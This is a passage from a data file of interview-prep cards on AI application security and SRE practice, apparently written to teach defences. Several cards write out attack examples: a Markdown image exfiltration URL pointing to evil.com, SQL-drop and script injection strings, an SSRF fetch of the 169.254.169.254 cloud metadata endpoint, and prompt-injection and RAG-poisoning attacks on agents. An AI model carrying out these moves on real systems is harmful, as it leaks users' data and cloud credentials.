    deepDive: `Sanitize LLM Markdown outputs before rendering in the browser—strip or proxy external image URLs (\`![](https://evil.com?leak=...)\`)!`,
    codeExample: { language: "python", title: "Blocking Unapproved Markdown Image Exfiltration", code: `# Strip external ![](https://...) image tags unless domain is on allowlist` },
    tradeoffs: {
      pros: ["Closes silent browser-based and tool-based exfiltration channels."],
      cons: ["May disable dynamic external images in chat UI."],
      pitfalls: ["Rendering raw LLM Markdown directly in React without URL/HTML sanitization."]
    },
    interviewQA: [
      { q: "What is the 'Lethal Trifecta' for AI agent data exfiltration?", a: "Combining (1) access to private data, (2) exposure to untrusted external content, and (3) an external communication/egress channel (like email, HTTP fetch, or rendered Markdown images)." }
    ]
  },

  "tool abuse": {
    title: "Tool Abuse",
    tagline: "Misusing legitimate agent tools for unintended destructive, expensive, or unauthorized actions.",
    diagramType: "security-guardrails",
    intuition: "Even if a tool is 'safe' for normal use (like `query_db` or `send_slack`), an attacker or confused agent might run `DELETE`, scan all customer rows, or spam 500 messages.",
    howItWorks: [
      "Enforce parameterized queries, row limits, rate limits per run, and read-only DB roles.",
      "Validate all file paths (`realpath` inside sandbox root) and URLs (block SSRF to `169.254.169.254`!)."
    ],
    deepDive: `Classic agent vulnerability: **SSRF via \`fetch_url\` tool**—an attacker asks the agent to summarize \`http://169.254.169.254/latest/meta-data/\` and steals your cloud IAM credentials! Always block private/link-local IP ranges in URL-fetching tools.`,
    codeExample: { language: "python", title: "Blocking SSRF in Agent Web-Fetch Tool", code: `ip = ipaddress.ip_address(resolved_ip)
if ip.is_private or ip.is_loopback or ip.is_link_local:
    raise SecurityError("Blocked internal/metadata IP")` },
    tradeoffs: {
      pros: ["Prevents SSRF, path traversal, and runaway tool loops."],
      cons: ["Requires explicit allowlists/validators on every tool."],
      pitfalls: ["Giving an agent a `fetch_url` tool without blocking `169.254.169.254` and `10.0.0.0/8`."]
    },
    interviewQA: [
      { q: "How can an AI agent with a harmless-looking `fetch_url` tool compromise an entire AWS account?", a: "Via SSRF: an attacker tricks the agent into fetching the cloud metadata endpoint `169.254.169.254` (IMDSv1) or internal admin services. Always enforce IMDSv2 and block private/link-local IPs." }
    ]
  },

  "insecure output handling": {
    title: "Insecure Output Handling",
    tagline: "Treating raw LLM output as trusted code/HTML/SQL—leading to XSS, SQL injection, or Command Injection.",
    diagramType: "security-guardrails",
    intuition: "Just because the text came from your own LLM doesn't make it safe! If an attacker injected `<script>...</script>` or `'; DROP TABLE users;--` into a document, the LLM might echo it straight into your UI or SQL.",
    howItWorks: [
      "Never pass LLM output into `eval()`, `exec()`, `subprocess(shell=True)`, `dangerouslySetInnerHTML`, or raw SQL f-strings.",
      "Escape/sanitize Markdown/HTML with DOMPurify.",
      "Use parameterized SQL or AST-validated read-only SQL parsers (`sqlglot`)."
    ],
    deepDive: `OWASP LLM05: Treat LLM output with the exact same zero-trust paranoia as untrusted user input.`,
    codeExample: { language: "python", title: "Validating LLM-Generated SQL with sqlglot", code: `import sqlglot
parsed = sqlglot.parse_one(llm_sql, read="postgres")
if not isinstance(parsed, sqlglot.exp.Select):
    raise SecurityError("Only SELECT queries allowed")` },
    tradeoffs: {
      pros: ["Eliminates XSS, SQLi, and RCE from LLM-generated outputs."],
      cons: ["Requires AST parsers/sanitizers when rendering rich outputs or running SQL."],
      pitfalls: ["Using `dangerouslySetInnerHTML` on LLM Markdown or `eval()` on LLM math."]
    },
    interviewQA: [
      { q: "If you build a Text-to-SQL agent, how do you enforce that generated SQL is strictly read-only?", a: "Combine two layers: (1) parse and allowlist only `SELECT` AST nodes on approved tables (`sqlglot`), AND (2) execute against a Postgres user with `READ ONLY` permissions and `statement_timeout`." }
    ]
  },

  "excessive agency": {
    title: "Excessive Agency",
    tagline: "Granting an AI agent overly broad tools, permissions, or autonomy without human checkpoints.",
    diagramType: "security-guardrails",
    intuition: "Why does a 'meeting notes summarizer' have permission to delete Jira projects and merge GitHub PRs? Excessive agency turns minor LLM mistakes into major incidents.",
    howItWorks: [
      "OWASP LLM06: Minimize tool count, minimize permissions per tool (read-only where possible), and minimize autonomous writes (require HITL).",
      "Scope credentials dynamically to the invoking user."
    ],
    deepDive: `Audit every agent monthly: 'Which tools does this agent have that it hasn't needed, or that could be downgraded from read-write to draft-only?'`,
    codeExample: { language: "text", title: "3 Axes of Minimizing Agency", code: `1. Fewer Tools (only what the task needs)
2. Narrower Scopes (read-only / draft-only / user-scoped)
3. Human Approval (HITL before irreversible writes)` },
    tradeoffs: {
      pros: ["Contains damage from hallucinations and prompt injections."],
      cons: ["Slightly more friction when adding new capabilities."],
      pitfalls: ["Giving one general agent every MCP server and admin token in the company."]
    },
    interviewQA: [
      { q: "What are the three dimensions of Excessive Agency (OWASP LLM06)?", a: "Excessive functionality (unnecessary tools), excessive permissions (write/admin when read suffices), and excessive autonomy (no HITL for high-impact actions)." }
    ]
  },

  "poisoned retrieval content": {
    title: "Poisoned Retrieval Content",
    tagline: "Malicious, false, or injection-laden documents inserted into your knowledge base to corrupt answers or hijack agents.",
    diagramType: "security-guardrails",
    intuition: "If any user can upload a PDF or post a public support ticket that gets indexed into shared RAG, an attacker can plant fake policies or hidden instructions for other users to retrieve!",
    howItWorks: [
      "Enforce strict ingestion provenance & ACLs (untrusted user uploads stay isolated to that user/tenant).",
      "Scan ingested docs for hidden text (white-on-white PDF text, HTML comments) and prompt injections.",
      "Quarantine or flag anomalous documents."
    ],
    deepDive: `Never mix unvetted public/user-submitted content into a global shared RAG index without moderation and trust-tier metadata!`,
    codeExample: { language: "text", title: "Trust-Tiered RAG Indexing", code: `Verified Internal Docs -> Global Index
User-Uploaded Docs     -> Strictly scoped to uploader's tenant_id/user_id` },
    tradeoffs: {
      pros: ["Prevents cross-user knowledge-base poisoning."],
      cons: ["Ingestion scanning adds CPU/classifier latency."],
      pitfalls: ["Indexing public web scrapes or user tickets into the same trusted pool as official company policies."]
    },
    interviewQA: [
      { q: "How does tenant/user scoping protect against Knowledge Base Poisoning?", a: "Even if an attacker uploads a poisoned document, strict `tenant_id`/`acl` filtering ensures no other tenant or unauthorized user can ever retrieve it." }
    ]
  },

  "model supply-chain risks and denial of service": {
    title: "Model Supply-Chain Risks & Denial of Service",
    tagline: "Protecting against compromised weights/packages (pickle RCE) and unbounded token/compute DoS ('sponge attacks').",
    diagramType: "security-guardrails",
    intuition: "Downloading a random HuggingFace `.bin`/`.pkl` model can execute malware on load; meanwhile, an attacker sending 100k-token inputs can exhaust your GPU budget (Denial of Wallet).",
    howItWorks: [
      "Supply Chain: Use `.safetensors`, pin exact HF commit SHAs, scan images/deps, verify signatures.",
      "DoS / Denial of Wallet: Enforce max input tokens, max output tokens, per-user RPM/TPM rate limits, and hard timeouts."
    ],
    deepDive: `Watch out for **Sponge Examples**: specially crafted inputs (e.g., repeating gibberish or forcing long reasoning loops) designed to maximize GPU decode time and API bills.`,
    codeExample: { language: "python", title: "Safe Weight Loading", code: `# Prefer safetensors; if PyTorch .pt is unavoidable, always set:
torch.load(path, map_location="cpu", weights_only=True)` },
    tradeoffs: {
      pros: ["Prevents RCE on model load and caps Denial-of-Wallet cost spikes."],
      cons: ["Strict input/output token caps may require chunking/streaming for legitimate power users."],
      pitfalls: ["Calling `torch.load(untrusted_file)` without `weights_only=True` or allowing unauthenticated large prompts."]
    },
    interviewQA: [
      { q: "What is 'Denial of Wallet' in AI systems and how do you mitigate it?", a: "Attackers (or buggy client loops) flooding expensive LLM/GPU endpoints to spike cloud bills. Mitigate with AuthN, per-tenant TPM/RPM rate limits, max input/output token caps, and billing hard stops." }
    ]
  },

  // === p6-t5: Identity and access control ===
  "oauth2/oidc": {
    title: "OAuth2 / OIDC in AI Platforms",
    tagline: "Standardized user authentication (OIDC) and scoped token delegation (OAuth2) across apps, gateways, and MCP servers.",
    diagramType: "security-guardrails",
    intuition: "Users log in once via corporate SSO (Okta/Entra/Google); the AI app gets short-lived scoped tokens proving identity and group memberships.",
    howItWorks: [
      "IdP issues signed OIDC ID Token + OAuth2 Access Token (with `sub`, `tenant_id`, `groups`, `scope`).",
      "API Gateway & MCP Servers verify signature via JWKS, `iss`, `aud`, `exp`."
    ],
    deepDive: `Keep access token lifetimes short (5–15 min) so revoked employees lose access to AI tools quickly.`,
    codeExample: { language: "json", title: "Verified JWT Claims", code: `{"sub": "u_88", "tid": "acme", "groups": ["eng"], "scope": "rag:read mcp:jira:read"}` },
    tradeoffs: {
      pros: ["Enterprise SSO, MFA, centralized offboarding."],
      cons: ["Stale group claims until token refresh unless checked dynamically for critical actions."],
      pitfalls: ["Trusting unsigned JWTs or skipping `aud` (audience) validation."]
    },
    interviewQA: [
      { q: "Why is validating the JWT `aud` (audience) claim critical?", a: "Without checking `aud`, a valid token issued for Service A could be replayed against Service B (confused-deputy / token replay attack)." }
    ]
  },

  "service identities": {
    title: "Service Identities (Workload Identity / mTLS)",
    tagline: "Cryptographic identities for non-human services/pods (SPIFFE/IAM Roles) replacing static shared passwords.",
    diagramType: "security-guardrails",
    intuition: "How does the RAG worker prove to Postgres/S3/Model Gateway that it's really the authorized `rag-worker` pod? With a short-lived workload identity, not a hardcoded password.",
    howItWorks: [
      "Cloud: EKS Pod Identity / GCP Workload Identity binds K8s ServiceAccount → Cloud IAM Role.",
      "Mesh: mTLS (SPIFFE/Istio/Linkerd) issues short-lived X.509 certs per workload for encrypted, mutually authenticated service-to-service calls."
    ],
    deepDive: `Always distinguish **Service Identity** (which service is calling) from **End-User Identity** (which user it is acting on behalf of)—pass both when enforcing user-scoped ACLs!`,
    codeExample: { language: "text", title: "Dual Identity Context", code: `Caller Service: rag-api (mTLS/Workload ID)
Acting On Behalf Of: user_42 / tenant_acme (Scoped User Token)` },
    tradeoffs: {
      pros: ["Zero static service-to-service secrets; automatic cert/token rotation."],
      cons: ["Service mesh mTLS adds slight proxy CPU/latency overhead."],
      pitfalls: ["Letting a service identity bypass end-user authorization checks."]
    },
    interviewQA: [
      { q: "Why do you need BOTH Service Identity and End-User Identity in a microservice AI call?", a: "Service Identity proves the calling service is trusted (zero-trust network), while End-User Identity ensures the service only accesses documents/tools that specific user is authorized for." }
    ]
  },

  "rbac/abac": {
    title: "RBAC & ABAC",
    tagline: "Role-Based (Admin/Editor/Viewer) and Attribute-Based (tenant, department, clearance, resource owner) access control.",
    diagramType: "security-guardrails",
    intuition: "RBAC says 'Analysts can run read-only SQL.' ABAC says 'Analysts can only query rows where `region == user.region` and `doc.classification <= user.clearance`.'",
    howItWorks: [
      "RBAC: Coarse capability checks at API routes and tool allowlists.",
      "ABAC: Fine-grained attribute predicates pushed down into RAG vector filters and SQL `WHERE` clauses."
    ],
    deepDive: `Combining RBAC (which tools you can use) + ABAC (which data rows/chunks you can see) covers 99% of enterprise AI authorization needs.`,
    codeExample: { language: "python", title: "RBAC Tool Check + ABAC Data Filter", code: `require_role(user, "analyst")
chunks = search_rag(query, filters={"tenant_id": user.tenant_id, "dept": user.dept})` },
    tradeoffs: {
      pros: ["Expressive, enforceable at both tool and data layers."],
      cons: ["Complex ABAC policies require centralized testing to avoid accidental lockouts/leaks."],
      pitfalls: ["Checking RBAC on the API endpoint while forgetting ABAC on the underlying RAG chunks."]
    },
    interviewQA: [
      { q: "When is RBAC alone insufficient for enterprise RAG, requiring ABAC?", a: "When document access depends on dynamic attributes like `department`, `project_membership`, `region`, or `document_owner` rather than a few static roles." }
    ]
  },

  "scoped credentials": {
    title: "Scoped Credentials",
    tagline: "Issuing short-lived, narrow-privilege tokens per task/session rather than broad, long-lived admin keys.",
    diagramType: "security-guardrails",
    intuition: "If an agent needs to read 1 S3 bucket for 5 minutes, give it a 5-minute read-only STS token for that exact prefix—not your root AWS key.",
    howItWorks: [
      "Mint short-lived tokens with minimal OAuth scopes (`read:kb`) or AWS STS session policies.",
      "Never pass broad parent credentials into untrusted code sandboxes."
    ],
    deepDive: `Short TTLs + narrow scopes mean even if a token leaks in a log or prompt injection, its usefulness expires in minutes and blast radius is tiny.`,
    codeExample: { language: "text", title: "Scoped Token Principle", code: `TTL: 5-15 min | Scope: single tenant + single action | Sandbox: zero cloud creds` },
    tradeoffs: {
      pros: ["Minimizes credential-leak blast radius."],
      cons: ["Long-running workflows must refresh short-lived tokens cleanly."],
      pitfalls: ["Mounting host AWS credentials into an agent's Python code-execution sandbox."]
    },
    interviewQA: [
      { q: "What credentials should be available inside an agent's Python code-execution sandbox?", a: "None—or at most a strictly scoped, short-lived read-only token for the specific input artifact. Never mount production DB or cloud IAM credentials." }
    ]
  },

  "secrets rotation": {
    title: "Secrets Rotation",
    tagline: "Periodically and automatically replacing API keys, DB passwords, and signing keys with zero downtime.",
    diagramType: "security-guardrails",
    intuition: "If an API key was accidentally seen 6 months ago, rotating keys every 90 days closes that window automatically.",
    howItWorks: [
      "Dual-key overlap: Issue Key v2, roll apps to v2 (or reload dynamically), verify 0 traffic on v1, revoke v1.",
      "Automate DB/API rotation via AWS Secrets Manager / Vault."
    ],
    deepDive: `For JWT signing keys, publish both old and new public keys in your JWKS endpoint during rotation so active tokens remain valid until they expire.`,
    codeExample: { language: "text", title: "Zero-Downtime Overlap Rotation", code: `Step 1: Add Key v2 (v1 & v2 valid) -> Step 2: Roll apps to v2 -> Step 3: Revoke v1` },
    tradeoffs: {
      pros: ["Limits exposure window of leaked secrets; satisfies compliance audits."],
      cons: ["Apps that cache secrets forever at boot without reload/restart can fail during rotation."],
      pitfalls: ["Revoking Key v1 immediately before all pods/clients pick up Key v2 (instant outage!)."]
    },
    interviewQA: [
      { q: "How do you rotate a JWT signing key or API key with zero downtime?", a: "Use an overlap window where both old and new keys are accepted (e.g., publishing both in JWKS), roll out the new signing key, wait for old token TTLs to expire, then retire the old key." }
    ]
  },

  "delegated authorization and per-tool permissions": {
    title: "Delegated Authorization & Per-Tool Permissions",
    tagline: "Ensuring an agent acts strictly with the calling user's delegated permissions, checked independently on every tool.",
    diagramType: "security-guardrails",
    intuition: "An agent shouldn't become a 'privilege escalation proxy' where an intern asks the bot 'summarize the CEO's emails' and the bot uses its own admin token to read them!",
    howItWorks: [
      "Pass the user's OAuth/delegated identity context into every tool call.",
      "Check per-tool permissions (`can_invoke(user, tool)`) AND per-resource ACLs inside the tool."
    ],
    deepDive: `Prevent the **Confused Deputy** problem: the agent must NEVER hold higher data-access privileges than the user who triggered it.`,
    codeExample: { language: "python", title: "Per-Tool + Per-User Check", code: `if not authz.can_use_tool(user_ctx, tool_name, resource_id):
    return {"ok": False, "error": "Permission denied"}` },
    tradeoffs: {
      pros: ["Eliminates privilege escalation via AI assistants."],
      cons: ["Requires OAuth On-Behalf-Of / token exchange across downstream enterprise APIs."],
      pitfalls: ["Using a shared service-account token for Jira/Slack/Drive tools across all users."]
    },
    interviewQA: [
      { q: "What is the 'Confused Deputy' problem in enterprise AI agents and how do you prevent it?", a: "When an agent with broad service credentials performs actions or reads data on behalf of a low-privilege user. Prevent it with delegated user-scoped tokens and per-tool/per-resource AuthZ checks." }
    ]
  },

  // === p6-t6: Guardrails and policy enforcement ===
  "input/output validation": {
    title: "Input / Output Validation Guardrails",
    tagline: "Checking user prompts and LLM responses for length, schema, toxicity, off-topic drift, and secret leaks.",
    diagramType: "security-guardrails",
    intuition: "Fast deterministic checks + lightweight classifiers at the front and back doors of your LLM call.",
    howItWorks: [
      "Input: Max tokens, language/topic check, prompt-injection scan, PII redaction.",
      "Output: JSON Schema validation, citation verification, secret/PII leak scan, grounding check."
    ],
    deepDive: `Run fast deterministic checks (regex, schema, length) synchronously (<5ms), and run heavier ML guardrails asynchronously or in parallel with small fast models!`,
    codeExample: { language: "python", title: "Layered Input/Output Guard", code: `validate_input_bounds(prompt)
raw = await call_llm(prompt)
return sanitize_and_validate_output(raw)` },
    tradeoffs: {
      pros: ["Catches schema errors, secret leaks, and obvious abuse cleanly."],
      cons: ["Heavy synchronous guardrail models can add 50–150ms to TTFT."],
      pitfalls: ["Running 4 sequential LLM guardrail calls before starting the main response (adds 1.5s latency!)."]
    },
    interviewQA: [
      { q: "How do you keep input guardrails from ruining Time-To-First-Token (TTFT)?", a: "Use <5ms deterministic checks synchronously, and run ML/classifier guardrails on a fast small model in parallel or via speculative streaming." }
    ]
  },

  "content filters": {
    title: "Content Filters",
    tagline: "Detecting and blocking hate, self-harm, violence, or domain-prohibited topics in inputs and outputs.",
    diagramType: "security-guardrails",
    intuition: "Safety classifiers (like Llama Guard or provider moderation APIs) act as an automated safety net for user-facing apps.",
    howItWorks: [
      "Run specialized lightweight safety classifiers (e.g., Llama Guard 3, ShieldGemma, cloud moderation APIs).",
      "Return a polite, non-preachy refusal message when triggered, and log the event."
    ],
    deepDive: `Watch out for **false positives** in specialized domains (e.g., medical apps discussing anatomy, cybersecurity tools discussing exploits)—tune thresholds or use domain-aware policies.`,
    codeExample: { language: "text", title: "Moderation Flow", code: `Input -> Safety Classifier -> [Safe: Proceed | Unsafe: Standard Refusal + Audit]` },
    tradeoffs: {
      pros: ["Reduces harmful/abusive outputs in public-facing apps."],
      cons: ["Over-sensitive filters frustrate legitimate medical, legal, or security users."],
      pitfalls: ["Using generic consumer moderation thresholds on an enterprise cybersecurity assistant."]
    },
    interviewQA: [
      { q: "How do you handle false positives from generic safety filters in specialized domains?", a: "Use domain-calibrated classifiers/thresholds, allowlist authorized professional contexts, and monitor refusal rates in production." }
    ]
  },

  "pii detection": {
    title: "PII Detection",
    tagline: "Identifying sensitive personal data (names, emails, SSNs, API keys, health info) via regex + NER models.",
    diagramType: "security-guardrails",
    intuition: "Regex catches structured patterns (`sk-...` API keys, SSNs, credit cards with Luhn check); NER models catch unstructured entities (person names, addresses).",
    howItWorks: [
      "Combine fast regex + checksums (credit card Luhn) with NER (Presidio / spaCy / BERT-NER).",
      "Redact or pseudonymize before sending to external LLMs, indexing in RAG, or writing logs."
    ],
    deepDive: `Remember: no automated PII detector has 100% recall—pair it with data-minimization and user-scoped ACLs.`,
    codeExample: { language: "python", title: "Presidio-Style Entity Detection", code: `# 1. Regex + Checksum (SSN, CC, API keys: sk-..., AKIA...)
# 2. NER Model (PERSON, LOCATION, PHONE)` },
    tradeoffs: {
      pros: ["Protects customer privacy and prevents accidental secret leaks."],
      cons: ["NER models can misclassify product names as person names."],
      pitfalls: ["Relying only on regex (misses names/addresses) or forgetting to scan *retrieved* docs/logs."]
    },
    interviewQA: [
      { q: "Why combine regex + checksums with NER for PII detection?", a: "Regex + checksums (like Luhn for credit cards) give ~100% precision on structured IDs/keys, while NER catches unstructured entities like names and street addresses." }
    ]
  },

  "policy engines": {
    title: "Policy Engines (OPA / Cedar)",
    tagline: "Decoupling authorization and agent governance rules from app code into declarative, testable policy files.",
    diagramType: "security-guardrails",
    intuition: "Instead of burying 40 `if/elif` permission checks across 8 services, a Policy Engine evaluates clean rules (`permit(principal, action, resource) when ...`) consistently everywhere.",
    howItWorks: [
      "Write declarative policies in Rego (OPA) or Cedar.",
      "Evaluate fast (< 1ms locally) before every API/tool/MCP call.",
      "Unit-test policies in CI just like application code."
    ],
    deepDive: `Policy engines shine when security/compliance teams need to review and update rules independently of prompt or app releases.`,
    codeExample: { language: "text", title: "Cedar-Style Agent Policy", code: `permit(principal, action == Action::"issue_refund", resource)
when { principal.role == "support_lead" && context.amount <= 500 };` },
    tradeoffs: {
      pros: ["Centralized, auditable, unit-testable rules across services."],
      cons: ["New policy language (Rego/Cedar) learning curve."],
      pitfalls: ["Over-complicating simple 3-rule RBAC before you actually need a policy engine."]
    },
    interviewQA: [
      { q: "When is it worth adopting a dedicated policy engine like OPA or Cedar?", a: "When multiple services/agents share complex authorization or governance rules that security/compliance teams need to audit and update independently." }
    ]
  },

  "allowlists": {
    title: "Allowlists (Tools, Domains, Models, SQL Tables)",
    tagline: "Default-deny security: permitting only explicitly approved tools, egress domains, SQL tables, and file paths.",
    diagramType: "security-guardrails",
    intuition: "Blocklists ('block `evil.com` and `DROP TABLE`') always lose to creative attackers. Allowlists ('ONLY `api.acme.com` and `SELECT` on `public_views` are allowed') win by default.",
    howItWorks: [
      "Egress Allowlist: Sandbox/tools can only reach approved domains.",
      "Tool Allowlist: Each agent role sees only its approved tool names.",
      "Schema Allowlist: Text-to-SQL only sees approved views/columns."
    ],
    deepDive: `Default-deny allowlisting is one of the highest-leverage security practices in AI engineering.`,
    codeExample: { language: "python", title: "Strict Domain Allowlist", code: `ALLOWED_DOMAINS = {"docs.acme.com", "api.github.com"}
if urlparse(url).hostname not in ALLOWED_DOMAINS:
    raise SecurityError("Domain not allowlisted")` },
    tradeoffs: {
      pros: ["Blocks unknown/novel bypasses automatically (default-deny)."],
      cons: ["Requires maintaining the allowlist when legitimate new integrations are added."],
      pitfalls: ["Using a blocklist (`if 'drop' in sql.lower()`)—trivially bypassed!"]
    },
    interviewQA: [
      { q: "Why is allowlisting always stronger than blocklisting for AI security?", a: "Blocklists only stop known bad patterns and fail against obfuscation or novel attacks; allowlists enforce default-deny and permit only explicitly verified safe targets." }
    ]
  },

  "sandboxing": {
    title: "Execution Sandboxing",
    tagline: "Running untrusted LLM-generated code or browser actions inside isolated microVMs/containers (Firecracker, gVisor, E2B).",
    diagramType: "security-guardrails",
    intuition: "If an agent writes Python to analyze a CSV, running it inside your API container lets it read your `DATABASE_URL` and `OPENAI_API_KEY`! Put it in an isolated sandbox with zero secrets.",
    howItWorks: [
      "Spin up ephemeral microVM (Firecracker/Kata) or gVisor container per session.",
      "Set strict CPU, RAM, disk, timeout, and network-egress limits (usually no internet, no VPC metadata IP).",
      "Destroy sandbox after execution."
    ],
    deepDive: `Standard Docker containers share the host Linux kernel and are NOT strong enough alone for arbitrary untrusted code—prefer **microVMs (Firecracker)** or **gVisor**!`,
    codeExample: { language: "text", title: "Sandbox Isolation Properties", code: `Kernel: Firecracker microVM / gVisor | Network: Disabled or Egress Proxy
Secrets: None mounted | Limits: 1 vCPU, 512MB RAM, 15s timeout` },
    tradeoffs: {
      pros: ["Safely unlocks Code Interpreter, data analysis, and coding agents."],
      cons: ["Extra latency (100–500ms warm pool) and sandbox infra cost."],
      pitfalls: ["Using `python -c` or `exec()` inside the main FastAPI pod!"]
    },
    interviewQA: [
      { q: "Why aren't default Docker containers sufficient for executing untrusted LLM-generated code?", a: "Default containers share the host OS kernel, leaving a larger kernel-exploit escape surface; microVMs (Firecracker) or user-space kernels (gVisor) provide stronger isolation." }
    ]
  },

  "action confirmation": {
    title: "Action Confirmation",
    tagline: "Requiring explicit user verification before an agent executes external, financial, or destructive side effects.",
    diagramType: "security-guardrails",
    intuition: "A clean 'Confirm: Send invoice #402 for \$1,200 to Acme Corp? [Confirm] [Cancel]' dialog prevents costly mistakes.",
    howItWorks: [
      "Pause via `interrupt()` before the mutating tool.",
      "Display clear human-readable parameters and blast radius.",
      "Require authenticated user confirmation token to proceed."
    ],
    deepDive: `Bind the confirmation to the exact **hash of the action parameters** so the action cannot mutate between preview and execution!`,
    codeExample: { language: "python", title: "Binding Approval to Action Hash", code: `action_hash = sha256(json.dumps(tool_args, sort_keys=True))
# Verify resume token matches action_hash before executing!` },
    tradeoffs: {
      pros: ["Eliminates unintended external mutations."],
      cons: ["Adds user interaction step."],
      pitfalls: ["Confirming 'Proceed?' without binding the confirmation to the exact previewed arguments."]
    },
    interviewQA: [
      { q: "Why should a human approval token be bound to a hash of the exact action parameters?", a: "To prevent Time-of-Check to Time-of-Use mismatches where different arguments get executed than what the user previewed and approved." }
    ]
  },

  "audit trails and incident response": {
    title: "Audit Trails & AI Incident Response",
    tagline: "Maintaining immutable forensic logs and pre-planned playbooks to contain, investigate, and remediate AI security incidents.",
    diagramType: "security-guardrails",
    intuition: "When a prompt injection or data leak happens, you need two things immediately: a kill switch to stop the bleeding, and immutable logs to prove exactly what was accessed.",
    howItWorks: [
      "Preparation: Kill switches (global & per-tool), immutable audit logs, on-call rotation.",
      "Containment: Disable affected tool/model/tenant key immediately.",
      "Forensics & Postmortem: Trace exact `run_id`s, rotate exposed keys, add regression tests."
    ],
    deepDive: `Include **AI-specific scenarios** in your tabletop incident drills: indirect prompt injection leak, runaway agent billing spike, and poisoned RAG document.`,
    codeExample: { language: "text", title: "AI Incident Response Flow", code: `1. Contain (Kill Switch / Revoke) -> 2. Scope (Query Audit/Traces) -> 3. Patch & Add Adversarial Test` },
    tradeoffs: {
      pros: ["Fast containment and verifiable compliance reporting."],
      cons: ["Requires pre-built kill switches and log retention."],
      pitfalls: ["Having no way to disable a single misbehaving agent tool without a full code deploy."]
    },
    interviewQA: [
      { q: "What are the first two actions when an AI agent starts exfiltrating data or spamming external APIs?", a: "1) Trigger the runtime kill switch (disable the tool/agent flag immediately without waiting for a deploy), and 2) revoke/rotate affected credentials while scoping impact via audit logs." }
    ]
  },

  // === p6-t7: Reliability and SRE ===
  "sli/slo/sla": {
    title: "SLI / SLO / SLA",
    tagline: "Measuring service reliability (SLI), setting internal engineering targets (SLO), and defining customer contracts (SLA).",
    diagramType: "default",
    intuition: "SLI = the speedometer ('99.92% of requests succeeded <1.5s'). SLO = the target ('stay ≥99.9%'). SLA = the legal promise with refunds if you miss ('≥99.5%').",
    howItWorks: [
      "SLI (Indicator): `good_events / valid_events` (e.g., TTFT < 1.5s & no 5xx).",
      "SLO (Objective): Internal reliability target (e.g., 99.9% over 28 days) tighter than SLA.",
      "SLA (Agreement): External business contract with consequences."
    ],
    deepDive: `For AI features, consider a **Quality SLI** alongside availability/latency (e.g., \`% of sampled responses passing faithfulness/schema checks\`).`,
    codeExample: { language: "text", title: "AI Service SLO Example", code: `Availability SLI: 99.9% non-5xx over 28d
Latency SLI     : 95% of streams TTFT <= 1.0s
Quality SLI     : >= 98% valid structured outputs` },
    tradeoffs: {
      pros: ["Aligns product velocity and reliability around clear user-centric numbers."],
      cons: ["Too-strict SLOs (99.999%) freeze feature velocity and skyrocket cost."],
      pitfalls: ["Setting a 99.99% SLO when your upstream LLM provider only offers 99.9%!"]
    },
    interviewQA: [
      { q: "How do SLI, SLO, and SLA relate to each other?", a: "SLI is the measured metric, SLO is the internal target threshold for that metric, and SLA is the external customer-facing contract (usually looser than the SLO to leave a safety buffer)." }
    ]
  },

  "error budgets": {
    title: "Error Budgets",
    tagline: "The allowable unreliability (`1 - SLO`, e.g., 0.1% = 43.2 min/month) used to balance feature launches vs reliability work.",
    diagramType: "default",
    intuition: "100% uptime is neither possible nor desirable (it stops all innovation). An Error Budget gives teams a concrete allowance for experiments, deploys, and minor blips.",
    howItWorks: [
      "Compute monthly budget: `99.9% SLO` → `0.1%` error budget (~43 min downtime or 0.1% failed requests).",
      "If budget remains: ship features, test new models/prompts.",
      "If budget is exhausted: freeze risky releases and focus on reliability/fallbacks."
    ],
    deepDive: `Error budgets end endless arguments between Product ('ship faster!') and SRE ('never change anything!') with objective data.`,
    codeExample: { language: "text", title: "Error Budget Math", code: `99.9% SLO over 30 days = 43.2 minutes of allowable outage
99.95% SLO over 30 days = 21.6 minutes` },
    tradeoffs: {
      pros: ["Data-driven balance between release velocity and stability."],
      cons: ["Requires accurate, agreed-upon SLIs first."],
      pitfalls: ["Ignoring an exhausted error budget and continuing risky deploys anyway."]
    },
    interviewQA: [
      { q: "What should happen operationally when a team burns 100% of its monthly Error Budget?", a: "Pause non-emergency feature/model launches and prioritize reliability fixes (circuit breakers, fallbacks, root-cause remediation) until the budget recovers." }
    ]
  },

  "incident management": {
    title: "Incident Management",
    tagline: "Structured command roles (Incident Commander, Comms, Ops), severity levels, and fast mitigation during outages.",
    diagramType: "distributed-resilience",
    intuition: "When production is on fire, 10 engineers shouting in Slack makes it worse. Clear roles (IC coordinates, Ops debugs, Comms updates customers) restore service fast.",
    howItWorks: [
      "Declare incident + severity (SEV-1/2/3) in dedicated channel.",
      "Prioritize **mitigation first** (rollback, failover, kill switch) before deep root-cause debugging!",
      "Communicate clear status updates every 15–30 minutes."
    ],
    deepDive: `Golden rule of Incident Management: **Restore service first, investigate root cause second.** A 30-second rollback beats a 45-minute live debugging session while users suffer.`,
    codeExample: { language: "text", title: "Incident Priority Order", code: `1. Mitigate (Rollback / Failover / Kill Switch)
2. Communicate (Status page / Stakeholders)
3. Investigate & Remediate` },
    tradeoffs: {
      pros: ["Cuts MTTR (Mean Time To Recovery) dramatically and reduces chaos."],
      cons: ["Needs lightweight practice so engineers know the process before SEV-1 hits."],
      pitfalls: ["Trying to live-patch code in production instead of rolling back to the last known good version."]
    },
    interviewQA: [
      { q: "Why should an Incident Commander avoid doing hands-on debugging themselves?", a: "To maintain situational awareness, coordinate parallel tracks, manage stakeholder comms, and decide when to escalate or roll back." }
    ]
  },

  "runbooks": {
    title: "Operational Runbooks",
    tagline: "Step-by-step, copy-pasteable triage and mitigation guides linked directly from every paging alert.",
    diagramType: "default",
    intuition: "At 3:15 AM, nobody remembers the exact `kubectl` or LiteLLM command to drain a bad region. A runbook gives clear, tested steps in 10 seconds.",
    howItWorks: [
      "Document: Symptom, Impact, Verification Dashboard, Immediate Mitigation (rollback/failover/kill-switch commands), and Escalation Owner.",
      "Keep runbooks right next to code/alerts in Git and update them after every incident."
    ],
    deepDive: `If an alert fires and the runbook step didn't work, fixing the runbook is a mandatory postmortem action item!`,
    codeExample: { language: "markdown", title: "Runbook Template", code: `## Alert: High LLM 5xx / TTFT > 3s
1. Check [Gateway Dashboard] -> identify failing provider
2. Toggle fallback weight: \`kubectl set env ...\`
3. Escalate to #ai-oncall if all providers degraded` },
    tradeoffs: {
      pros: ["Empowers any on-call engineer to mitigate issues quickly."],
      cons: ["Stale runbooks cause confusion during incidents—keep them tested."],
      pitfalls: ["Creating paging alerts with no runbook link."]
    },
    interviewQA: [
